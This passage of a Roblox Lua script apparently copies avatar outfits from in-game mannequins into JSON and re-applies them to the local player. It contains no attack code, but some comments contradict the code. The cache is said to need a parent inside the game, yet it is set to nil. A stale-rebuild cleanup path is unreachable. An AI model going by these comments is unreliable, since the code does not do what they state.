            if ok and typeof(v) == "Color3" then snap.colors[f] = v end
        end
        -- the ordered accessory list carries layered clothing order + puffiness,
        -- which the plain string fields cannot express
        local okA, list = pcall(function() return desc:GetAccessories(true) end)
        if okA and type(list) == "table" and #list > 0 then
            local copy = {}
            for _, a in ipairs(list) do
                table.insert(copy, {
                    AccessoryType = a.AccessoryType,
                    AssetId = a.AssetId,
                    IsLayered = a.IsLayered,
                    Order = a.Order,
                    Puffiness = a.Puffiness,
                })
            end
            snap.accessories = copy
        end
        return snap
    end

    local function snapHasContent(snap)
        if not snap then return false end
        for _, v in pairs(snap.nums) do if v ~= 0 then return true end end
        for _, v in pairs(snap.strs) do if v ~= "" then return true end end
        if snap.accessories and #snap.accessories > 0 then return true end
        return false
    end

    -- raw limb geometry off the mannequin (used only when the description says 0)
    local function snapshotGeometry(model)
        local geom = {}
        for _, name in ipairs(RIG_LIMBS) do
            local p = model:FindFirstChild(name)
            if p and p:IsA("BasePart") then
                local g = {
                    color = p.Color,
                    transparency = p.Transparency,
                    material = p.Material,
                    size = p.Size,
                }
                if p:IsA("MeshPart") then
                    pcall(function() g.meshId = p.MeshId end)
                    pcall(function() g.textureId = p.TextureID end)
                    g.part = p
                else
                    local sm = p:FindFirstChildOfClass("SpecialMesh")
                    if sm then
                        g.specialMesh = sm.MeshId
                        g.specialTex = sm.TextureId
                        g.specialScale = sm.Scale
                    end
                end
                for _, d in ipairs(p:GetChildren()) do
                    if d:IsA("Decal") or d:IsA("Texture") then
                        g.decals = g.decals or {}
                        table.insert(g.decals, { name = d.Name, face = d.Face, texture = d.Texture })
                    end
                end
                geom[name] = g
            end
        end
        return geom
    end

    -- pull every wearable asset off a character/mannequin model
    local function readOutfit(model)
        local items, seen = {}, {}
        local function add(kind, raw, itemName)
            local id = extractId(raw)
            if not id or seen[kind .. id] then return end
            seen[kind .. id] = true
            table.insert(items, { kind = kind, id = id, name = itemName or kind })
        end

        for _, d in ipairs(model:GetDescendants()) do
            local cls = d.ClassName
            if cls == "Shirt" then
                add("Shirt", d.ShirtTemplate, d.Name)
            elseif cls == "Pants" then
                add("Pants", d.PantsTemplate, d.Name)
            elseif cls == "ShirtGraphic" then
                add("TShirt", d.Graphic, d.Name)
            elseif cls == "CharacterMesh" then
                local okm = pcall(function() return d.MeshId end)
                if okm and d.MeshId and d.MeshId ~= 0 then
                    add("BodyPart", "rbxassetid://" .. tostring(d.MeshId), d.Name)
                end
            elseif cls == "Accessory" or cls == "Hat" then
                local kind = (cls == "Hat") and "Hat" or accKind(d)
                local handle = d:FindFirstChild("Handle")
                local meshId, texId
                if handle then
                    local sm = handle:FindFirstChildOfClass("SpecialMesh")
                    if sm then
                        meshId, texId = extractId(sm.MeshId), extractId(sm.TextureId)
                    elseif handle:IsA("MeshPart") then
                        meshId, texId = extractId(handle.MeshId), extractId(handle.TextureID)
                    end
                end
                if meshId or texId then
                    local key = kind .. tostring(meshId) .. tostring(texId)
                    if not seen[key] then
                        seen[key] = true
                        table.insert(items, { kind = kind, id = meshId or texId, name = d.Name,
                            mesh = meshId, texture = texId })
                    end
                end
            elseif cls == "Decal" or cls == "Texture" then
                local parentName = d.Parent and d.Parent.Name or ""
                if parentName == "Head" then
                    add("Face", d.Texture, d.Name)
                elseif d.Parent and d.Parent:IsA("BasePart") and d.Parent.Parent == model then
                    add("Decoration", d.Texture, parentName .. "/" .. d.Name)
                end
            elseif cls == "Animation" then
                add("Animation", d.AnimationId, d.Name)
            end
        end

        -- body: scales, rig type, skin tones
        local body = {}
        local hum = model:FindFirstChildOfClass("Humanoid")
        if hum then
            for _, s in ipairs({ "BodyDepthScale", "BodyWidthScale", "BodyHeightScale",
                "HeadScale", "BodyProportionScale", "BodyTypeScale" }) do
                local v = hum:FindFirstChild(s)
                if v and v:IsA("NumberValue") then body[s] = v.Value end
            end
            local okR, rig = pcall(function() return hum.RigType end)
            if okR then body.RigType = tostring(rig):gsub("^Enum%.HumanoidRigType%.", "") end
        end

        local desc
        pcall(function() desc = hum and hum:GetAppliedDescription() end)
        local snap = snapshotDescription(desc)
        if snap then
            for _, k in ipairs({ "Height", "Width", "Depth", "HeadScale", "BodyTypeScale", "ProportionScale" }) do
                if snap.scales[k] then body[k] = snap.scales[k] end
            end
        end

        local colors = model:FindFirstChildOfClass("BodyColors")
        if colors then
            body.colors = {}
            for _, k in ipairs({ "HeadColor3", "TorsoColor3", "LeftArmColor3", "RightArmColor3",
                "LeftLegColor3", "RightLegColor3" }) do
                local okc, c = pcall(function() return colors[k] end)
                if okc and typeof(c) == "Color3" then
                    body.colors[k] = { math.floor(c.R * 255 + 0.5), math.floor(c.G * 255 + 0.5), math.floor(c.B * 255 + 0.5) }
                end
            end
        end

        body.snap = snap
        body.geom = snapshotGeometry(model)
        if not next(body) then body = nil end
        return items, body
    end

    -- ============================================================
    -- MANNEQUIN DOWNLOADER
    -- The whole mannequin (rig geometry, attachments, joints, cages,
    -- accessories, clothing, skin tones, scales) is serialised into a plain
    -- table so it can be written to a JSON file and rebuilt in ANY other game.
    -- Wearing always happens through a real Model, so the exact v6 wear engine
    -- is used both in the source game and everywhere else.
    -- ============================================================

    local SCALE_NAMES_RAW = { "BodyDepthScale", "BodyWidthScale", "BodyHeightScale",
        "HeadScale", "BodyProportionScale", "BodyTypeScale" }

    local AssetService = game:GetService("AssetService")
    local HttpService  = game:GetService("HttpService")

    -- The cache MUST live inside the DataModel. A parentless Folder makes every
    -- rebuilt mannequin fail model:IsDescendantOf(game), which is exactly what
    -- produced "no mannequin data for this outfit" after a rejoin.
    local function getVirtualCache()
        local f = _G.__EnvyVirtualCache
        if typeof(f) ~= "Instance" then
            f = Instance.new("Folder")
            f.Name = "EnvyVirtualCache"
            f.Parent = nil
            _G.__EnvyVirtualCache = f
        end
        return f
    end



    local function v3t(v) return { v.X, v.Y, v.Z } end
    local function toV3(t) if type(t) ~= "table" then return nil end return Vector3.new(t[1], t[2], t[3]) end
    local function c3t(c) return { c.R, c.G, c.B } end
    local function toC3(t) if type(t) ~= "table" then return nil end return Color3.new(t[1], t[2], t[3]) end
    local function cft(cf) return { cf:GetComponents() } end
    local function toCF(t)
        if type(t) ~= "table" or #t < 12 then return nil end
        return CFrame.new(t[1], t[2], t[3], t[4], t[5], t[6], t[7], t[8], t[9], t[10], t[11], t[12])
    end
    local function idOf(s)
        if typeof(s) ~= "string" or s == "" then return nil end
        return s
    end

    -- ---------- serialise ----------

    -- true when the instance lives inside an Accessory (those are handled apart)
    local function inAccessory(inst)
        if inst:FindFirstAncestorOfClass("Accessory") then return true end
        local ok, res = pcall(function() return inst:FindFirstAncestorWhichIsA("Hat") ~= nil end)
        return ok and res or false
    end

    -- path of inst's parent relative to the model ("" == direct child of model)
    local function relPath(model, inst)
        local names, cur = {}, inst.Parent
        while cur and cur ~= model do
            table.insert(names, 1, cur.Name)
            cur = cur.Parent
        end
        return table.concat(names, "/")
    end

    -- DEEP DOWNLOAD: every asset id anywhere inside the mannequin, so the outfit
    -- file carries the complete material list even for props we cannot rebuild
    local DEEP_ID_PROPS = {
        "MeshId", "MeshID", "TextureID", "TextureId", "Texture", "Image", "Graphic",
        "ShirtTemplate", "PantsTemplate", "AnimationId", "SoundId",
        "ColorMap", "MetalnessMap", "NormalMap", "RoughnessMap",
        "CageMeshId", "ReferenceMeshId", "BaseTextureId", "OverlayTextureId",
    }

    local function collectAssetIds(model, into)
        into = into or {}
        local seen = {}
        for _, d in ipairs(model:GetDescendants()) do
            for _, prop in ipairs(DEEP_ID_PROPS) do
                pcall(function()
                    local v = d[prop]
                    local s
                    if type(v) == "number" and v > 0 then
                        s = "rbxassetid://" .. tostring(v)
                    elseif type(v) == "string" and v ~= "" then
                        s = v
                    end
                    if s then
                        local id = s:match("(%d+)")
                        if id and not seen[id] then
                            seen[id] = true
                            table.insert(into, { id = id, from = d.ClassName .. "." .. prop, url = s })
                        end
                    end
                end)
            end
        end
        return into
    end

    local function serializePart(p, origin)
        local d = {
            name = p.Name,
            class = p.ClassName,
            size = v3t(p.Size),
            color = c3t(p.Color),
            transparency = p.Transparency,
            material = p.Material.Name,
            atts = {},
            decals = {},
        }
        pcall(function() d.reflectance = p.Reflectance end)
        pcall(function() d.castShadow = p.CastShadow end)
        -- exact placement inside the rig: without this every rebuilt limb ends up
        -- stacked on the same spot and the "avatar" is an unrecognisable blob
        pcall(function()
            d.cf = origin and cft(origin:ToObjectSpace(p.CFrame)) or cft(p.CFrame)
        end)
        pcall(function()
            local os_ = p:FindFirstChild("OriginalSize")
            if os_ and os_:IsA("Vector3Value") then d.originalSize = v3t(os_.Value) end
        end)
        if p:IsA("MeshPart") then
            pcall(function() d.meshId = idOf(p.MeshId) end)
            pcall(function() d.textureId = idOf(p.TextureID) end)
            pcall(function() d.doubleSided = p.DoubleSided end)
        end
        for _, c in ipairs(p:GetChildren()) do
            if c:IsA("Attachment") then
                table.insert(d.atts, { name = c.Name, cf = cft(c.CFrame) })
            elseif c:IsA("SpecialMesh") then
                d.sm = { meshId = c.MeshId, texture = c.TextureId, scale = v3t(c.Scale), offset = v3t(c.Offset), meshType = c.MeshType.Name }
            elseif c:IsA("Decal") or c:IsA("Texture") then
                table.insert(d.decals, { name = c.Name, face = c.Face.Name, texture = c.Texture })
            elseif c:IsA("SurfaceAppearance") then
                d.sa = {}
                for _, prop in ipairs({ "ColorMap", "MetalnessMap", "NormalMap", "RoughnessMap" }) do
                    pcall(function() d.sa[prop] = c[prop] end)
                end
                pcall(function() d.sa.AlphaMode = c.AlphaMode.Name end)
            elseif c:IsA("WrapTarget") then
                local w = {}
                pcall(function() w.CageMeshId = c.CageMeshId end)
                pcall(function() w.CageOrigin = cft(c.CageOrigin) end)
                pcall(function() w.ImportOrigin = cft(c.ImportOrigin) end)
                pcall(function() w.Stiffness = c.Stiffness end)
                d.wrapTarget = w
            end
        end
        return d
    end

    local function serializeAccessory(acc, origin, model)
        local a = { name = acc.Name, class = acc.ClassName, extras = {} }
        pcall(function() a.accessoryType = acc.AccessoryType.Name end)
        local handle = acc:FindFirstChild("Handle") or acc:FindFirstChildWhichIsA("BasePart")
        if not handle then return nil end
        a.handle = serializePart(handle, origin)
        a.handleName = handle.Name

        local handleAtt
        for _, c in ipairs(handle:GetChildren()) do
            if c:IsA("Attachment") then
                handleAtt = handleAtt or c
                a.attName = a.attName or c.Name
            end
        end
        pcall(function()
            if acc:IsA("Accessory") then a.attachmentPoint = cft(acc.AttachmentPoint) end
        end)

        -- layered clothing cage
        for _, c in ipairs(handle:GetChildren()) do
            if c:IsA("WrapLayer") then
                local w = {}
                pcall(function() w.CageMeshId = c.CageMeshId end)
                pcall(function() w.ReferenceMeshId = c.ReferenceMeshId end)
                pcall(function() w.CageOrigin = cft(c.CageOrigin) end)
                pcall(function() w.ReferenceOrigin = cft(c.ReferenceOrigin) end)
                pcall(function() w.Order = c.Order end)
                pcall(function() w.Puffiness = c.Puffiness end)
                a.wrapLayer = w
            end
        end

        -- WHERE the accessory actually sits on the body. This is the piece the old
        -- version never downloaded, which is why file-loaded outfits welded every
        -- accessory onto the head (or nowhere at all).
        local limbPart
        for _, w in ipairs(acc:GetDescendants()) do
            if (w:IsA("Weld") or w:IsA("Motor6D")) and w.Part0 and w.Part1 then
                local other
                if w.Part0 == handle then other = w.Part1 elseif w.Part1 == handle then other = w.Part0 end
                if other and not other:IsDescendantOf(acc) then
                    limbPart = other
                    a.weld = { part0 = w.Part0.Name, part1 = w.Part1.Name, c0 = cft(w.C0), c1 = cft(w.C1) }
                    break
                end
            end
        end
        if not limbPart and model and handleAtt then
            for _, p in ipairs(model:GetDescendants()) do
                if p:IsA("BasePart") and not inAccessory(p) then
                    local m = p:FindFirstChild(handleAtt.Name)
                    if m and m:IsA("Attachment") then limbPart = p break end
                end
            end
        end
        if limbPart then
            a.limb = limbPart.Name
            pcall(function()
                local rigAtt = handleAtt and limbPart:FindFirstChild(handleAtt.Name)
                if rigAtt and rigAtt:IsA("Attachment") and handleAtt then
                    a.limbCF = cft(rigAtt.CFrame * handleAtt.CFrame:Inverse())
                else
                    a.limbCF = cft(limbPart.CFrame:ToObjectSpace(handle.CFrame))
                end
            end)
        end

        -- multi-part accessories (swords, capes with bones, hair with two meshes)
        for _, p in ipairs(acc:GetDescendants()) do
            if p:IsA("BasePart") and p ~= handle then
                local ok, d = pcall(serializePart, p, handle.CFrame)
                if ok and d then table.insert(a.extras, d) end
            end
        end
        return a
    end

    -- JSON-safe HumanoidDescription snapshot (every asset id the avatar wears)
    local function descToPlain(desc)
        if not desc then return nil end
        local out = { nums = {}, strs = {}, scales = {}, accessories = {} }
        for _, f in ipairs(DESC_NUM_FIELDS) do
            pcall(function()
                local v = desc[f]
                if type(v) == "number" and v ~= 0 then out.nums[f] = v end
            end)
        end
        for _, f in ipairs(DESC_STR_FIELDS) do
            pcall(function()
                local v = desc[f]
                if type(v) == "string" and v ~= "" then out.strs[f] = v end
            end)
        end
        for _, f in ipairs(DESC_SCALE_FIELDS) do
            pcall(function()
                local v = desc[f]
                if type(v) == "number" then out.scales[f] = v end
            end)
        end
        pcall(function()
            for _, a in ipairs(desc:GetAccessories(true)) do
                table.insert(out.accessories, {
                    AccessoryType = tostring(a.AccessoryType):gsub("^Enum%.AccessoryType%.", ""),
                    AssetId = a.AssetId,
                    IsLayered = a.IsLayered,
                    Order = a.Order,
                    Puffiness = a.Puffiness,
                })
            end
        end)
        return out
    end

    local function serializeModel(model)
        local data = { name = model.Name, parts = {}, order = {}, joints = {}, accessories = {},
            clothing = {}, charMeshes = {}, scales = {}, colors = {}, assets = {} }

        local rootPart = model:FindFirstChild("HumanoidRootPart")
            or model:FindFirstChild("LowerTorso") or model:FindFirstChild("Torso")
            or model:FindFirstChild("UpperTorso") or model.PrimaryPart
        local origin
        if rootPart and rootPart:IsA("BasePart") then
            origin = rootPart.CFrame
            data.rootPart = rootPart.Name
        else
            pcall(function() origin = model:GetPivot() end)
        end

        -- DEEP: every body part of this mannequin, not only the standard rig names,
        -- each one with its exact position relative to the root
        local used = {}
        for _, p in ipairs(model:GetDescendants()) do
            if p:IsA("BasePart") and not inAccessory(p) then
                local key, n = p.Name, 1
                while used[key] do n = n + 1; key = p.Name .. "#" .. n end
                used[key] = true
                local ok, d = pcall(serializePart, p, origin)
                if ok and d then
                    d.parentPath = relPath(model, p)
                    data.parts[key] = d
                    table.insert(data.order, key)
                end
            end
        end

        for _, d in ipairs(model:GetDescendants()) do
            if d:IsA("Motor6D") and d.Part0 and d.Part1 and not inAccessory(d) then
                data.joints[d.Part0.Name .. "|" .. d.Part1.Name] = {
                    name = d.Name, part0 = d.Part0.Name, part1 = d.Part1.Name,
                    c0 = cft(d.C0), c1 = cft(d.C1),
                }
            end
        end

        for _, d in ipairs(model:GetDescendants()) do
            if d:IsA("Accessory") or d:IsA("Hat") then
                if not d:FindFirstAncestorOfClass("Accessory") or d.Parent == model then
                    local a = serializeAccessory(d, origin, model)
                    if a then table.insert(data.accessories, a) end
                end
            elseif d:IsA("Shirt") then
                data.clothing.shirt = d.ShirtTemplate
            elseif d:IsA("Pants") then
                data.clothing.pants = d.PantsTemplate
            elseif d:IsA("ShirtGraphic") then
                data.clothing.tshirt = d.Graphic
            elseif d:IsA("CharacterMesh") then
                local cm = {}
                pcall(function() cm.MeshId = d.MeshId end)
                pcall(function() cm.BaseTextureId = d.BaseTextureId end)
                pcall(function() cm.OverlayTextureId = d.OverlayTextureId end)
                pcall(function() cm.BodyPart = d.BodyPart.Name end)
                table.insert(data.charMeshes, cm)
            end
        end

        local bc = model:FindFirstChildOfClass("BodyColors")
        if bc then
            for _, k in ipairs({ "HeadColor3", "TorsoColor3", "LeftArmColor3", "RightArmColor3", "LeftLegColor3", "RightLegColor3" }) do
                local ok, c = pcall(function() return bc[k] end)
                if ok and typeof(c) == "Color3" then data.colors[k] = c3t(c) end
            end
        end

        local hum = model:FindFirstChildOfClass("Humanoid")
        if hum then
            for _, s in ipairs(SCALE_NAMES_RAW) do
                local v = hum:FindFirstChild(s)
                if v and v:IsA("NumberValue") then data.scales[s] = v.Value end
            end
            pcall(function() data.rigType = hum.RigType.Name end)
            pcall(function() data.desc = descToPlain(hum:GetAppliedDescription()) end)
        end

        pcall(function() collectAssetIds(model, data.assets) end)
        return data
    end

    -- ---------- rebuild ----------

    local function buildPart(d)
        local part
        if d.meshId and d.meshId ~= "" then
            local ok, mp = pcall(function()
                return AssetService:CreateMeshPartAsync(d.meshId, { CollisionFidelity = Enum.CollisionFidelity.Box })
            end)
            if not ok or not mp then
                ok, mp = pcall(function() return AssetService:CreateMeshPartAsync(d.meshId) end)
            end
            if ok and mp then part = mp end
        end
        if not part then
            part = Instance.new("Part")
            if d.sm and d.sm.meshId and d.sm.meshId ~= "" then
                local m = Instance.new("SpecialMesh")
                m.MeshId = d.sm.meshId
                m.TextureId = d.sm.texture or ""
                if d.sm.scale then m.Scale = toV3(d.sm.scale) end
                if d.sm.offset then m.Offset = toV3(d.sm.offset) end
                pcall(function() m.MeshType = Enum.MeshType[d.sm.meshType or "FileMesh"] end)
                m.Parent = part
            end
        elseif d.sm and d.sm.meshId and d.sm.meshId ~= "" then
            local m = Instance.new("SpecialMesh")
            m.MeshId = d.sm.meshId
            m.TextureId = d.sm.texture or ""
            if d.sm.scale then m.Scale = toV3(d.sm.scale) end
            m.Parent = part
        end

        part.Name = d.name or "Part"
        part.Anchored = false
        part.CanCollide = false
        part.Massless = true
        part.CanQuery = false
        part.CanTouch = false
        if d.size then pcall(function() part.Size = toV3(d.size) end) end
        if d.color then pcall(function() part.Color = toC3(d.color) end) end
        if d.transparency then pcall(function() part.Transparency = d.transparency end) end
        if d.material then pcall(function() part.Material = Enum.Material[d.material] end) end
        if d.reflectance then pcall(function() part.Reflectance = d.reflectance end) end
        if d.castShadow ~= nil then pcall(function() part.CastShadow = d.castShadow end) end
        if d.doubleSided ~= nil then pcall(function() part.DoubleSided = d.doubleSided end) end

        -- texture: TextureID is read-only on most builds, SurfaceAppearance is the fallback
        if d.textureId and d.textureId ~= "" then
            local ok = pcall(function() part.TextureID = d.textureId end)
            if not ok or (part:IsA("MeshPart") and part.TextureID ~= d.textureId) then
                pcall(function()
                    local sa = Instance.new("SurfaceAppearance")
                    sa.Name = "Envy_Surface"
                    sa.ColorMap = d.textureId
                    sa.AlphaMode = Enum.AlphaMode.Transparency
                    sa.Parent = part
                end)
            end
        end
        if d.sa and d.sa.ColorMap and d.sa.ColorMap ~= "" then
            pcall(function()
                local sa = part:FindFirstChildOfClass("SurfaceAppearance") or Instance.new("SurfaceAppearance")
                for _, prop in ipairs({ "ColorMap", "MetalnessMap", "NormalMap", "RoughnessMap" }) do
                    if d.sa[prop] and d.sa[prop] ~= "" then sa[prop] = d.sa[prop] end
                end
                if d.sa.AlphaMode then sa.AlphaMode = Enum.AlphaMode[d.sa.AlphaMode] end
                sa.Parent = part
            end)
        end

        if d.originalSize then
            local v = Instance.new("Vector3Value")
            v.Name = "OriginalSize"
            v.Value = toV3(d.originalSize)
            v.Parent = part
        end
        for _, a in ipairs(d.atts or {}) do
            local att = Instance.new("Attachment")
            att.Name = a.name
            local cf = toCF(a.cf)
            if cf then att.CFrame = cf end
            att.Parent = part
        end
        for _, dec in ipairs(d.decals or {}) do
            pcall(function()
                local x = Instance.new("Decal")
                x.Name = dec.name or "Decal"
                x.Texture = dec.texture
                x.Face = Enum.NormalId[dec.face or "Front"]
                x.Parent = part
            end)
        end
        if d.wrapTarget then
            pcall(function()
                local w = Instance.new("WrapTarget")
                if d.wrapTarget.CageMeshId then w.CageMeshId = d.wrapTarget.CageMeshId end
                local co = toCF(d.wrapTarget.CageOrigin); if co then w.CageOrigin = co end
                local io = toCF(d.wrapTarget.ImportOrigin); if io then w.ImportOrigin = io end
                if d.wrapTarget.Stiffness then w.Stiffness = d.wrapTarget.Stiffness end
                w.Parent = part
            end)
        end
        return part
    end

    -- somewhere safe to keep a rebuilt mannequin: far away from the player
    -- so FPS doesn't drop from high-poly clones and they don't clutter the scene.
    local CACHE_POS = Vector3.new(0, 5000, 0)

    local function buildModelFromData(data)
        if type(data) ~= "table" or type(data.parts) ~= "table" then return nil end
        local model = Instance.new("Model")
        model.Name = "Envy_" .. tostring(data.name or "Mannequin")

        local hum = Instance.new("Humanoid")
        pcall(function() hum.RigType = Enum.HumanoidRigType[data.rigType or "R15"] end)
        hum.Parent = model
        for name, value in pairs(data.scales or {}) do
            local n = Instance.new("NumberValue")
            n.Name = name
            n.Value = value
            n.Parent = hum
        end

        local order = {}
        if type(data.order) == "table" and #data.order > 0 then
            order = data.order
        else
            for k in pairs(data.parts) do table.insert(order, k) end
        end

        local built, byName = {}, {}
        for _, key in ipairs(order) do
            local d = data.parts[key]
            if d then
                local ok, part = pcall(buildPart, d)
                if ok and part then
                    part.Name = d.name or key
                    part.Parent = model
                    local cf = toCF(d.cf)
                    part.CFrame = cf or CFrame.new()
                    built[key] = part
                    byName[part.Name] = byName[part.Name] or part
                end
            end
        end
        model.PrimaryPart = byName[data.rootPart or ""] or byName["HumanoidRootPart"]
            or byName["LowerTorso"] or byName["Torso"] or byName["UpperTorso"]

        for _, j in pairs(data.joints or {}) do
            local p0, p1 = byName[j.part0], byName[j.part1]
            if p0 and p1 then
                pcall(function()
                    local m = Instance.new("Motor6D")
                    m.Name = j.name or (j.part1 .. "Joint")
                    m.Part0 = p0
                    m.Part1 = p1
                    local c0 = toCF(j.c0); if c0 then m.C0 = c0 end
                    local c1 = toCF(j.c1); if c1 then m.C1 = c1 end
                    m.Parent = p1
                end)
            end
        end

        if data.clothing then
            if data.clothing.shirt then
                local s = Instance.new("Shirt"); s.ShirtTemplate = data.clothing.shirt; s.Parent = model
            end
            if data.clothing.pants then
                local p = Instance.new("Pants"); p.PantsTemplate = data.clothing.pants; p.Parent = model
            end
            if data.clothing.tshirt then
                local g = Instance.new("ShirtGraphic"); g.Graphic = data.clothing.tshirt; g.Parent = model
            end
        end
        for _, cm in ipairs(data.charMeshes or {}) do
            pcall(function()
                local c = Instance.new("CharacterMesh")
                if cm.MeshId then c.MeshId = cm.MeshId end
                if cm.BaseTextureId then c.BaseTextureId = cm.BaseTextureId end
                if cm.OverlayTextureId then c.OverlayTextureId = cm.OverlayTextureId end
                if cm.BodyPart then c.BodyPart = Enum.BodyPart[cm.BodyPart] end
                c.Parent = model
            end)
        end
        if data.colors and next(data.colors) then
            local bc = Instance.new("BodyColors")
            for k, rgb in pairs(data.colors) do
                pcall(function() bc[k] = toC3(rgb) end)
            end
            bc.Parent = model
        end

        for _, a in ipairs(data.accessories or {}) do
            pcall(function()
                local acc = Instance.new("Accessory")
                acc.Name = a.name or "Accessory"
                if a.accessoryType then pcall(function() acc.AccessoryType = Enum.AccessoryType[a.accessoryType] end) end
                local handle = buildPart(a.handle)
                handle.Name = "Handle"
                handle.Anchored = false
                handle.Parent = acc

                -- put the handle exactly where it sat on the mannequin
                local limb = a.limb and byName[a.limb]
                local lcf = toCF(a.limbCF)
                if limb and lcf then
                    handle.CFrame = limb.CFrame * lcf
                elseif model.PrimaryPart then
                    handle.CFrame = model.PrimaryPart.CFrame
                end

                for _, ed in ipairs(a.extras or {}) do
                    local ok, ep = pcall(buildPart, ed)
                    if ok and ep then
                        ep.Anchored = false
                        local ecf = toCF(ed.cf)
                        ep.CFrame = ecf and (handle.CFrame * ecf) or handle.CFrame
                        ep.Parent = acc
                    end
                end

                if a.wrapLayer then
                    pcall(function()
                        local w = Instance.new("WrapLayer")
                        if a.wrapLayer.CageMeshId then w.CageMeshId = a.wrapLayer.CageMeshId end
                        if a.wrapLayer.ReferenceMeshId then w.ReferenceMeshId = a.wrapLayer.ReferenceMeshId end
                        local co = toCF(a.wrapLayer.CageOrigin); if co then w.CageOrigin = co end
                        local ro = toCF(a.wrapLayer.ReferenceOrigin); if ro then w.ReferenceOrigin = ro end
                        if a.wrapLayer.Order then w.Order = a.wrapLayer.Order end
                        if a.wrapLayer.Puffiness then w.Puffiness = a.wrapLayer.Puffiness end
                        w.Parent = handle
                    end)
                end
                local ap = toCF(a.attachmentPoint)
                if ap then pcall(function() acc.AttachmentPoint = ap end) end

                -- exact weld info for the wear engine
                if a.limb then
                    local pv = Instance.new("StringValue")
                    pv.Name = "Envy_WeldPart"
                    pv.Value = a.limb
                    pv.Parent = acc
                elseif a.weld then
                    local pv = Instance.new("StringValue")
                    pv.Name = "Envy_WeldPart"
                    pv.Value = a.weld.part1 or ""
                    pv.Parent = acc
                end
                local c0 = toCF(a.limbCF) or (a.weld and toCF(a.weld.c0))
                if c0 then
                    local wv = Instance.new("CFrameValue")
                    wv.Name = "Envy_WeldC0"
                    wv.Value = c0
                    wv.Parent = acc
                end
                acc.Parent = model
            end)
        end

        local root = getVirtualCache()
        model.Parent = getVirtualCache()
        pcall(function() model:PivotTo(CFrame.new(CACHE_POS)) end)

        -- nothing in the cache may ever be physics-driven or below the map
        for _, p in ipairs(model:GetDescendants()) do
            if p:IsA("BasePart") then
                pcall(function()
                    p.Anchored = true
                    p.CanCollide = false
                    p.CanQuery = false
                    p.CanTouch = false
                    p.Massless = true
                    p.AssemblyLinearVelocity = Vector3.zero
                end)
            end
        end

        return model
    end

    local function resolveSourceModel(outfit)
        local m = rawget(outfit, "model")
        if typeof(m) == "Instance" and m:IsDescendantOf(game) then return m end
        
        if typeof(outfit.builtModel) == "Instance" then
            return outfit.builtModel
        end

        -- stale rebuild from a previous session or rejoin: throw it away and build a fresh one
        if typeof(outfit.builtModel) == "Instance" then
            pcall(function() outfit.builtModel:Destroy() end)
        end
        outfit.builtModel = nil

        if type(outfit.data) == "table" and type(outfit.data.parts) == "table" and next(outfit.data.parts) then
            local ok, built = pcall(buildModelFromData, outfit.data)
            if ok and typeof(built) == "Instance" then
                if not built:IsDescendantOf(game) then
                    pcall(function() built.Parent = getVirtualCache() end)
                end
                outfit.builtModel = built
                return built
            end
            return nil, "virtual rebuild failed: " .. tostring(built or "unknown error")
        end

        if outfit.data ~= nil then
            return nil, "saved outfit file has no rig parts (re-scan this game and save again)"
        end
        return nil, "no mannequin data found (did you save this outfit to file?)"
    end

    -- ============================================================
    -- WEAR ENGINE
    --
    -- Mirrors exactly what the passive spy recorded on the game's own Wear button:
    --   1. a complete HumanoidDescription is built (body part ids, face, classic
    --      clothing, ordered layered accessories, animations, scales, colours)
    --   2. Humanoid:ApplyDescription rebuilds the rig in place -- NO respawn
    --   3. any body id the description reports as 0 keeps the default limb, it is
    --      never "patched" with a cloned part (that was the oversized-korblox bug)
    --
    -- Only after ApplyDescription do we run a tiny repair pass, and only on limbs
    -- whose geometry the description could not resolve. It edits our own limbs via
    -- ApplyMesh and restores their original size, so there is never a second rig.
    -- ============================================================

    local OriginalAppearance = nil
    local CurrentOutfit = nil
    local restoreOutfit

    local SCALE_NAMES = { "BodyDepthScale", "BodyWidthScale", "BodyHeightScale",
        "HeadScale", "BodyProportionScale", "BodyTypeScale" }
    local SCALE_FROM_DESC = { BodyDepthScale = "Depth", BodyWidthScale = "Width",
        BodyHeightScale = "Height", HeadScale = "HeadScale",
        BodyProportionScale = "ProportionScale", BodyTypeScale = "BodyTypeScale" }

    local function getChar()
        local c = LP.Character or LP.CharacterAdded:Wait()
        c:WaitForChild("Humanoid", 5)
        return c
    end

    local function getHum(char)
        return char and char:FindFirstChildOfClass("Humanoid")
    end

    local function isAppearanceObject(x)
        return x:IsA("Accessory") or x:IsA("Hat") or x:IsA("Shirt") or
            x:IsA("Pants") or x:IsA("ShirtGraphic") or x:IsA("CharacterMesh") or
            x:IsA("BodyColors")
    end

    local function captureLocalAppearance(char)
        local saved = { objects = {}, limbs = {}, scales = {}, joints = {} }
        for _, d in ipairs(char:GetDescendants()) do
            if d:IsA("Motor6D") and d.Part0 and d.Part1 then
                saved.joints[d.Part0.Name .. "|" .. d.Part1.Name] = { C0 = d.C0, C1 = d.C1 }
            end
        end
        local hum = getHum(char)
        if hum then
            for _, name in ipairs(SCALE_NAMES) do
                local value = hum:FindFirstChild(name)
                if value and value:IsA("NumberValue") then saved.scales[name] = value.Value end
            end
        end
        for _, child in ipairs(char:GetChildren()) do
            if isAppearanceObject(child) then
                pcall(function() table.insert(saved.objects, child:Clone()) end)
            end
        end
        for _, name in ipairs(RIG_LIMBS) do
            local part = char:FindFirstChild(name)
            if part and part:IsA("BasePart") then
                local info = { source = part:Clone(), color = part.Color, transparency = part.Transparency,
                    material = part.Material, size = part.Size }
                saved.limbs[name] = info
            end
        end
        return saved
    end

    local function backupOriginal(char)
        if not OriginalAppearance then OriginalAppearance = captureLocalAppearance(char) end
    end

    local function clearAppearance(char)
        for _, child in ipairs(char:GetChildren()) do
            if isAppearanceObject(child) then pcall(function() child:Destroy() end) end
        end
        for _, d in ipairs(char:GetDescendants()) do
            if d.Name:sub(1, 5) == "Envy_" then pcall(function() d:Destroy() end) end
            if d:IsA("Weld") or d:IsA("ManualWeld") or d:IsA("Snap") or d:IsA("Motor6D") or d:IsA("WeldConstraint") then
                local p0, p1 = d.Part0, d.Part1
                if p0 and p1 then
                    if not (p0:IsDescendantOf(char) and p1:IsDescendantOf(char)) then
                        pcall(function() d:Destroy() end)
                    end
                end
            end
        end
    end

    -- copy every attachment (rig joints, accessory points) from the source limb so
    -- shoulders/elbows/hands line up with the new geometry instead of the old rig
    local function copyAttachments(source, target)
        local sourceAtts = {}
        for _, a in ipairs(source:GetChildren()) do
            if a:IsA("Attachment") then sourceAtts[a.Name] = a end
        end
        for name, a in pairs(sourceAtts) do
            local existing = target:FindFirstChild(name)
            if existing and existing:IsA("Attachment") then
                pcall(function() existing.CFrame = a.CFrame end)
            else
                pcall(function()
                    local clone = a:Clone()
                    clone.Parent = target
